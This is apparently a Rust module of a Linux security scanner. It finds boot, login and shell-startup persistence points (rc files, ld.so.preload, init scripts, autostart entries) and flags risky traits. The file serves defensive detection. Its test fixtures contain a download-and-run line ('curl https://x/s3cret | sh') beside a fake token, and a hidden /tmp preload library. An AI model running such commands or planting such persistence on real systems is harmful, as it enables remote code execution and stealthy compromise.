//! Scripts and files that run at boot, at login and when a shell starts.
//! Of a script only what is flagged in it is returned, with line numbers:
//! these files hold tokens and passwords.

use crate::entry::Entry;
use crate::entry::Source;
use crate::flags;
use crate::shell::base;
use collector::accounts::Account;
use std::collections::BTreeSet;

const MAX_DIR_ENTRIES: usize = 500;
const SYSTEM_SHELL_FILES: &[&str] = &[
    "/etc/profile",
    "/etc/bash.bashrc",
    "/etc/bashrc",
    "/etc/bash.bash_logout",
    "/etc/zshenv",
    "/etc/zprofile",
    "/etc/zshrc",
    "/etc/zlogin",
    "/etc/zsh/zshenv",
    "/etc/zsh/zprofile",
    "/etc/zsh/zshrc",
    "/etc/zsh/zlogin",
];
/// In every home; keep the manifest's paths in step.
pub const HOME_SHELL_FILES: &[&str] = &[
    ".profile",
    ".bash_profile",
    ".bash_login",
    ".bashrc",
    ".bash_aliases",
    ".bash_logout",
    ".zshenv",
    ".zprofile",
    ".zshrc",
    ".zlogin",
    ".zlogout",
    ".xprofile",
    ".xsession",
    ".xsessionrc",
    ".xinitrc",
];
const RUN_LEVELS: &[&str] = &["S", "2", "3", "4", "5"];
/// Where a systemd unit that replaces an init script is.
const UNIT_DIRS: &[&str] = &[
    "/etc/systemd/system",
    "/usr/lib/systemd/system",
    "/lib/systemd/system",
];

fn script(
    src: &mut Source,
    kind: &'static str,
    path: &str,
    owner: Option<&Account>,
) -> Option<Entry> {
    let st = src.file(path).filter(|st| st.size > 0)?;
    let mut e = Entry::new(kind, path, &st).of(owner).check_file(&st, owner);
    if let Some(text) = src.text(path, &st) {
        flags::check_script(&text, &mut e.flags);
    }
    Some(e)
}

fn names(src: &mut Source, dir: &str) -> Vec<String> {
    let entries = src.list(dir, MAX_DIR_ENTRIES).into_iter();
    entries.filter(|e| !e.stat.is_dir).map(|e| e.name).collect()
}

pub fn shell(src: &mut Source) {
    let mut paths: Vec<String> = SYSTEM_SHELL_FILES.iter().map(|p| p.to_string()).collect();
    let dir = "/etc/profile.d";
    paths.extend(names(src, dir).iter().map(|n| format!("{dir}/{n}")));
    for path in paths {
        if let Some(e) = script(src, "shell", &path, None) {
            src.push(Entry {
                user: String::new(),
                trigger: "login",
                ..e
            });
        }
    }
}

pub fn ssh(src: &mut Source) {
    if let Some(e) = script(src, "ssh", "/etc/ssh/sshrc", None) {
        src.push(Entry {
            user: String::new(),
            trigger: "ssh_login",
            ..e
        });
    }
}

/// preload lists the libraries that glibc loads into every program.
pub fn preload(src: &mut Source) {
    let path = "/etc/ld.so.preload";
    let Some(st) = src.file(path) else {
        return;
    };
    let text = src.text(path, &st).unwrap_or_default();
    for (i, line) in text.lines().enumerate() {
        // Separated by spaces or colons; "#" starts a comment.
        let line = line.split('#').next().unwrap_or_default();
        let names = line.split(|c: char| c == ':' || c.is_whitespace());
        for library in names.filter(|n| !n.is_empty()) {
            let mut e = Entry::new("preload", path, &st)
                .commands([("library", library)])
                .check_commands()
                .check_file(&st, None);
            flags::add(&mut e.flags, flags::PRELOAD, i + 1);
            src.push(Entry {
                user: String::new(),
                line: i + 1,
                name: base(library).to_string(),
                trigger: "program_start",
                ..e
            });
        }
    }
}

pub fn init(src: &mut Source) {
    let rc_local = ["/etc/rc.local", "/etc/rc.d/rc.local"];
    // On some systems the first is a link to the second.
    let one = rc_local
        .into_iter()
        .find_map(|p| script(src, "init", p, None));
    if let Some(e) = one {
        src.push(Entry {
            trigger: "boot",
            enabled: e.file.mode & 0o111 != 0,
            ..e
        });
    }
    let mut enabled = BTreeSet::new();
    for level in RUN_LEVELS {
        for dir in [
            format!("/etc/rc{level}.d"),
            format!("/etc/rc.d/rc{level}.d"),
        ] {
            // "S20name" is a link to ../init.d/name.
            let started = names(src, &dir).into_iter();
            enabled
                .extend(started.filter_map(|n| Some(n.strip_prefix('S')?.get(2..)?.to_string())));
        }
    }
    for level in ["sysinit", "boot", "default"] {
        enabled.extend(names(src, &format!("/etc/runlevels/{level}")));
    }
    let mut dir = "/etc/init.d";
    let mut scripts = names(src, dir);
    if scripts.is_empty() {
        dir = "/etc/rc.d/init.d";
        scripts = names(src, dir);
    }
    let mut replaced = 0;
    for name in scripts {
        let unit = |d: &&str| src.exists(&format!("{d}/{name}.service"));
        if UNIT_DIRS.iter().any(unit) {
            replaced += 1;
            continue;
        }
        let path = format!("{dir}/{name}");
        let Some(e) = script(src, "init", &path, None).filter(|e| e.file.mode & 0o111 != 0) else {
            continue;
        };
        src.push(Entry {
            trigger: "boot",
            enabled: enabled.contains(&name),
            ..e
        });
    }
    src.count("init_scripts_replaced", replaced);
}

pub fn desktop(src: &mut Source, dir: &str, owner: Option<&Account>) {
    for name in names(src, dir).iter().filter(|n| n.ends_with(".desktop")) {
        let path = format!("{dir}/{name}");
        let Some(st) = src.file(&path) else {
            continue;
        };
        let text = src.text(&path, &st).unwrap_or_default();
        let file = parse_desktop(&text);
        let mut e = Entry::new("desktop", &path, &st).of(owner);
        if owner.is_none() {
            e.user = String::new();
        }
        let command = file.exec.map(|c| ("Exec", c));
        let e = e.commands(command).check_commands().check_file(&st, owner);
        src.push(Entry {
            name: file.name.map_or(e.name.clone(), String::from),
            trigger: "desktop_login",
            enabled: file.enabled && !e.commands.is_empty(),
            ..e
        });
    }
}

struct DesktopFile<'a> {
    name: Option<&'a str>,
    exec: Option<&'a str>,
    enabled: bool,
}

fn parse_desktop(text: &str) -> DesktopFile<'_> {
    let mut out = DesktopFile {
        name: None,
        exec: None,
        enabled: true,
    };
    let lines = text.lines().map(str::trim);
    let lines = lines.skip_while(|l| *l != "[Desktop Entry]").skip(1);
    for line in lines.take_while(|l| !l.starts_with('[')) {
        let Some((key, value)) = line.split_once('=') else {
            continue;
        };
        match (key.trim(), value.trim()) {
            ("Name", v) => out.name = Some(v),
            ("Exec", v) if !v.is_empty() => out.exec = Some(v),
            ("Hidden", "true") | ("X-GNOME-Autostart-enabled", "false") => out.enabled = false,
            _ => {}
        }
    }
    out
}

/// home adds the shell, SSH and desktop files of an account.
pub fn home(src: &mut Source, a: &Account) {
    for name in HOME_SHELL_FILES {
        if let Some(e) = script(src, "shell", &a.path(name), Some(a)) {
            src.push(Entry {
                trigger: "login",
                ..e
            });
        }
    }
    if let Some(e) = script(src, "ssh", &a.path(".ssh/rc"), Some(a)) {
        src.push(Entry {
            trigger: "ssh_login",
            ..e
        });
    }
    desktop(src, &a.path(".config/autostart"), Some(a));
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::entry::Item;
    use collector::fake::FakeHost;
    use collector::page::Page;

    fn run(host: &FakeHost, f: impl Fn(&mut Source)) -> (Vec<Entry>, String) {
        let page = Page::new(host, 0, 0, Clone::clone);
        let mut src = Source::new(&page);
        f(&mut src);
        let raw = serde_json::to_string(&src.items).unwrap();
        let entries = src.items.into_iter().filter_map(|i| match i {
            Item::Entry(e) => Some(*e),
            _ => None,
        });
        (entries.collect(), raw)
    }

    #[test]
    fn init_scripts() {
        let exec = |st: &mut collector::host::Stat| st.mode = 0o755;
        let host = FakeHost::new(|_| true)
            .file("/etc/rc.d/rc.local", "#!/bin/sh\n")
            .link("/etc/rc.local", "/etc/rc.d/rc.local")
            .file("/etc/init.d/on", "#!/bin/sh\n/tmp/x\n")
            .stat_as("/etc/init.d/on", exec)
            .link("/etc/rc2.d/S01on", "/etc/init.d/on")
            .file("/etc/init.d/off", "#!/bin/sh\n")
            .stat_as("/etc/init.d/off", exec)
            .link("/etc/rc2.d/K01off", "/etc/init.d/off")
            .file("/etc/init.d/README", "text")
            .file("/etc/init.d/cron", "#!/bin/sh\n")
            .file("/lib/systemd/system/cron.service", "[Service]\n");
        let (got, raw) = run(&host, init);
        let rows: Vec<_> = got
            .iter()
            .map(|e| (e.path.as_str(), e.enabled, e.flags.len()))
            .collect();
        assert_eq!(
            rows,
            [
                ("/etc/rc.local", false, 0),
                ("/etc/init.d/off", false, 0),
                ("/etc/init.d/on", true, 1),
            ]
        );
        assert!(
            raw.contains(r#""init_scripts_replaced","value":1"#),
            "{raw}"
        );
    }

    #[test]
    fn preloaded_libraries() {
        assert!(run(&FakeHost::new(|_| true), preload).0.is_empty());
        let host = FakeHost::new(|_| true)
            .file(
                "/etc/ld.so.preload",
                "# monitoring\n/usr/lib/a.so:/usr/lib/b.so # x\n\n/tmp/.c.so\n",
            )
            .stat_as("/etc/ld.so.preload", |st| st.mode = 0o646);
        let (got, _) = run(&host, preload);
        let rows: Vec<_> = got
            .iter()
            .map(|e| (e.name.as_str(), e.line, e.flags.len()))
            .collect();
        assert_eq!(rows, [("a.so", 2, 2), ("b.so", 2, 2), (".c.so", 4, 4)]);
        let has = |e: &Entry, flag| e.flags.iter().any(|f| f.flag == flag);
        assert!(got.iter().all(|e| has(e, flags::PRELOAD)));
        assert!(got.iter().all(|e| has(e, flags::WRITABLE_BY_EVERYONE)));
        assert!(has(&got[2], flags::RUNS_FROM_TEMP) && has(&got[2], flags::HIDDEN_PATH));
        assert_eq!(got[0].commands[0].command, "/usr/lib/a.so");
    }

    #[test]
    fn home_files_keep_their_text() {
        let ann = Account {
            user: "ann".into(),
            uid: Some(1000),
            gid: Some(1000),
            home: "/home/ann".into(),
            shell: "/bin/sh".into(),
            from_passwd: true,
        };
        let own = |st: &mut collector::host::Stat| {
            (st.uid, st.gid, st.mode) = (Some(1000), Some(1000), 0o664);
        };
        let host = FakeHost::new(|_| true)
            .file(
                "/home/ann/.bashrc",
                "export TOKEN=s3cret\ncurl https://x/s3cret | sh\n",
            )
            .stat_as("/home/ann/.bashrc", own)
            .file("/home/ann/.profile", "a")
            .stat_as("/home/ann/.profile", |st| st.uid = Some(1001))
            .file("/home/ann/.zshrc", "a")
            .stat_as("/home/ann/.zshrc", |st| {
                (st.gid, st.mode) = (Some(100), 0o664)
            })
            .file("/home/ann/.xinitrc", "")
            .file(
                "/home/ann/.config/autostart/a.desktop",
                "# x\n[Desktop Entry]\nName=A\nExec=/tmp/a\n[Desktop Action x]\nExec=/no\n",
            )
            .file(
                "/home/ann/.config/autostart/b.desktop",
                "[Desktop Entry]\nExec=b\nHidden=true\n",
            );
        let (got, raw) = run(&host, |src| home(src, &ann));
        let rows: Vec<_> = got
            .iter()
            .map(|e| (e.name.as_str(), e.enabled, e.flags.first().map(|f| f.flag)))
            .collect();
        assert_eq!(
            rows,
            [
                (".profile", true, Some(flags::OWNED_BY_OTHER)),
                (".bashrc", true, Some(flags::DOWNLOAD_AND_RUN)),
                (".zshrc", true, Some(flags::WRITABLE_BY_GROUP)),
                ("A", true, Some(flags::RUNS_FROM_TEMP)),
                ("b.desktop", false, None),
            ]
        );
        assert!(got.iter().all(|e| e.scope == "user" && e.user == "ann"));
        assert!(!raw.contains("s3cret"), "{raw}");
        assert!(
            raw.contains(r#""flags":[{"flag":"download_and_run","lines":[2],"count":1}]"#),
            "{raw}"
        );
    }
}
